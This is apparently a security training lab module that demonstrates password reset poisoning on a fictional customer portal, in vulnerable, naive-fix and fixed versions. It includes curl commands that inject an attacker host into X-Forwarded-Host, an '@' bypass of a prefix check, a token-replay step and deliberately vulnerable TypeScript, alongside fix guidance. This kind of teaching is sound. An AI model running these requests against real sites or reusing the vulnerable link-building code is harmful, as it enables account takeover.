---
id: reset-host-poisoning
category: A04
vulnerability: Password reset poisoning
title: A reset link that points where the request says
target: portal
entry: reset
modes: vulnerable, naive, fixed
order: 70
cwe: CWE-640
severity: 4
severity_reason: One click on a genuine Nordvik email hands the customer's account to the attacker
reset-before: true
guide-3-field: secret
guide-3-submit: default
guide-8-field: customer
guide-9-field: secret
guide-9-submit: default
guide-13-field: secret
guide-13-submit: default
guide-16-field: secret
guide-16-submit: default
guide-1-why: The attacker asks for Erik's reset, as the "Forgot your password?" form does, with one more header: `X-Forwarded-Host` names the attacker's own server. The portal answers `200`, as it does for anyone.
guide-2-why: Erik's own mailbox at Fjordpost Mail, in his own browser.
guide-3-why: His mailbox password. The newest mail is a genuine "Reset your Nordvik password" from Nordvik, and its link starts with `http://127.0.0.1:8091/oob/vulnerable/`: the attacker's server.
guide-4-why: Erik didn't ask for a reset, but the mail is real, so he clicks to see what it is. The click takes his browser, and the token in the link, to the attacker's server.
guide-5-why: The attacker's server logs every request. Its Callbacks page shows the path Erik's click carried, `…/reset/choose?token=` and 64 hex characters: his reset token.
guide-6-why: The tool takes the newest token from the collector's log and posts it to the real portal's reset page with a new password, `taken-over-4`: "Your password has been changed."
guide-7-why: The portal's sign-in, in the Victim pane.
guide-8-why: Erik's customer name.
guide-9-why: The password the attacker chose. "Welcome back, erik.lund": the attacker is in Erik's account, and Erik's own password no longer works.
guide-10-why: The team's fix: the header counts only when it starts with the portal's own host. The same request as before: Erik gets a mail whose link is the portal's own.
guide-11-why: The header now starts with `127.0.0.1:8082`, the portal's host, then `@`. The check passes. In a URL, everything before `@` is a user name, and the host comes after it.
guide-12-why: Erik's mailbox again.
guide-13-why: Two new mails: the older one links to the portal, the newest to `http://127.0.0.1:8082@127.0.0.1:8091/oob/naive/…`. It looks like the portal's address, and it goes to the attacker's server.
guide-14-why: Fixed builds the link from its own configuration. The same `@` header, sent once more.
guide-15-why: Erik's mailbox once more.
guide-16-why: The newest mail links to `http://127.0.0.1:8082/v/reset-host-poisoning/fixed/reset/choose?token=…`, the portal itself, whatever the request said. Only Erik can open it.
summary-vulnerability: The reset mail's link is built from the `X-Forwarded-Host` header, so the request decides where the mail's link points.
summary-exploit: Erik's click on a genuine Nordvik mail sends his token to the attacker, who sets a new password and signs in as Erik.
summary-fix: The link's host comes from the portal's own configuration; the header is ignored, so only Erik can open his link.
guide-6-highlight: Your password has been changed.
guide-9-highlight: Welcome back, erik.lund
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html
source: portal/src/variants/reset-host-poisoning
---

## What

"Forgot your password?" on the customer portal emails a link. Whoever opens it may choose a new password, so the
token in it is as good as the password. Here the token is strong: 32 random bytes, used once, valid for 15 minutes.
Nobody can guess it.

But the mail has to say where the link goes, and the portal builds that address from the request that asked for the
reset: the `X-Forwarded-Host` header (which a proxy in front of the app sets), or else `Host`. The designers pictured
one kind of request, a customer in a browser asking for their own reset. Anyone can ask for anyone's reset, though,
and send any header they like. So the attacker asks for Erik's reset with their own server in that header, and Nordvik
itself mails Erik a genuine message whose link sends his token to the attacker. That is **password reset poisoning**,
and an **insecure design**: an address the server should know is taken from the client.

The Victim pane is Erik's own browser. The attacker sits outside, in the terminal, and reaches the portal directly
(the lab's gateway, like most real front ends, refuses an unknown `Host`, so the attack goes around it). Their server is
the collector at `{{collector}}`, which logs every request to its `/oob/` paths. Reset before presenting this again:
Erik's password stays changed, and the portal mails at most three live links per customer and mode.

## Demo

**1. Vulnerable.** The attacker asks the portal to reset Erik's password, as the "Forgot your password?" form does,
with their own server in `X-Forwarded-Host`:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Host: {{collector}}/oob/vulnerable' -d customer=erik.lund http://10.68.0.12:3000/v/reset-host-poisoning/vulnerable/reset
```

`200`. Erik's mailbox at Fjordpost Mail, in his browser:

```victim-mail
erik.lund@nordvik.example
```

His mailbox password:

```victim
kanelbulle-88
```

The newest mail is a genuine "Reset your Nordvik password" from Nordvik. Its link starts with
`http://{{collector}}/oob/vulnerable/`. Erik didn't ask for a reset, but the mail is real, so he clicks it:

```victim-bot
erik-opens-reset-mail
```

His browser opened the attacker's server, and the link carried his token there. The attacker's Callbacks page:

```attacker-web
loot/oob
```

The newest line is Erik's click: `/oob/vulnerable/v/reset-host-poisoning/vulnerable/reset/choose?token=` and his
token. The attacker takes it from the log and chooses a new password with it, on the real portal:

```attacker-terminal
/opt/tools/reset-loot.py vulnerable taken-over-4
```

`token … → Your password has been changed.` Sign in as Erik in the Victim pane:

```victim-link
login
```

```victim
erik.lund
```

```victim
taken-over-4
```

"Welcome back, erik.lund", and his invoices. His own password no longer works.

**2. Naive fix.** Reset the customer portal first, then switch to *Naive fix* (press `2`). The developers now use the
header only when it starts with the portal's own host, `127.0.0.1:8082`. The same request:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Host: {{collector}}/oob/naive' -d customer=erik.lund http://10.68.0.12:3000/v/reset-host-poisoning/naive/reset
```

Erik gets a mail whose link is the portal's own. So the attacker starts the header with the portal's host, then `@`:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Host: 127.0.0.1:8082@{{collector}}/oob/naive' -d customer=erik.lund http://10.68.0.12:3000/v/reset-host-poisoning/naive/reset
```

Erik's mailbox:

```victim-mail
erik.lund@nordvik.example
```

```victim
kanelbulle-88
```

Two new mails. The older one links to the portal. The newest links to
`http://127.0.0.1:8082@{{collector}}/oob/naive/v/reset-host-poisoning/naive/reset/choose?token=…`: it starts like
the portal's address, but in a URL everything before `@` is a user name, and the host is the attacker's. The rest goes
as in Vulnerable: Erik's click carries the token to Callbacks · naive, and `reset-loot.py naive` changes his password.

**3. Fixed.** Reset the customer portal first, then switch to *Fixed* (press `3`). The same `@` request:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-Host: 127.0.0.1:8082@{{collector}}/oob/fixed' -d customer=erik.lund http://10.68.0.12:3000/v/reset-host-poisoning/fixed/reset
```

```victim-mail
erik.lund@nordvik.example
```

```victim
kanelbulle-88
```

The newest mail links to `http://127.0.0.1:8082/v/reset-host-poisoning/fixed/reset/choose?token=…`, the portal
itself. The header changed nothing, and only Erik can open his link.

## Why

`vulnerable.ts` builds the link's start from the request:

```ts
export const linkOrigin: LinkOrigin = (req) => `http://${req.get("x-forwarded-host") ?? req.get("host") ?? new URL(PORTAL_ORIGIN).host}`;
```

- `Host` and `X-Forwarded-Host` are request headers: the client writes them. A proxy in front of the app may set
  `X-Forwarded-Host`, but a request that goes around the proxy, or a proxy that passes the client's header on, brings
  whatever the client wrote.
- The mail is genuine. It comes from Nordvik, names Erik, and arrives just after a reset was asked for. Mail filters
  and training both let it through; one click is enough, and Erik doesn't even need to type anything.
- The strong token doesn't help. It is unguessable, but the portal itself hands it to the attacker's server inside the
  link.

The naive fix checks the header's start:

```ts
return host.startsWith(new URL(PORTAL_ORIGIN).host) ? `http://${host}` : PORTAL_ORIGIN;
```

- `startsWith` checks text, not a host. `127.0.0.1:8082@127.0.0.1:8091/…` starts with the portal's host, but a URL
  parser reads everything before `@` as a user name and the host after it, so the browser goes to the attacker's
  server. The check compared the first characters of a string; the browser decides by the parsed host.

## Fix

`fixed.ts` takes the link's start from the portal's own configuration, never from the request:

```ts
export const linkOrigin: LinkOrigin = () => PORTAL_ORIGIN;
```

- **Configure the public address.** A link the application mails (a reset, a sign-in link, an invitation) starts with
  an origin from configuration (`PORTAL_ORIGIN` here; in frameworks a "base URL" or "site URL" setting), so no
  header decides where a token goes.
- **If the app must serve several hosts,** compare the whole parsed host with an allowlist (`new URL(...).host ===`
  one of them), never a prefix of the text, and refuse anything else.
- **At the edge,** the proxy sets `X-Forwarded-Host` itself and drops the client's, and the app trusts forwarded
  headers only from that proxy (Express's `trust proxy` setting, for example).
- The rest of the reset stays as it was: a strong random token, stored as a hash, used once, for 15 minutes, at most
  three live links per customer and mode.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A link that carries a secret must point where the server says, not where the request says. `Host` and
  `X-Forwarded-Host` are the client's input.
- A strong token is not enough: an attacker who chooses the link's address doesn't need to guess the token, the
  victim's click delivers it.
- Build mailed links from configured origins; when a host must come from a request, compare the parsed host with an
  exact allowlist.
- Weakness: [CWE-640: Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html),
  with [CWE-807: Reliance on Untrusted Inputs in a Security Decision](https://cwe.mitre.org/data/definitions/807.html).
- Further reading: the [OWASP Forgot Password Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html),
  which warns against building the reset URL from the `Host` header.
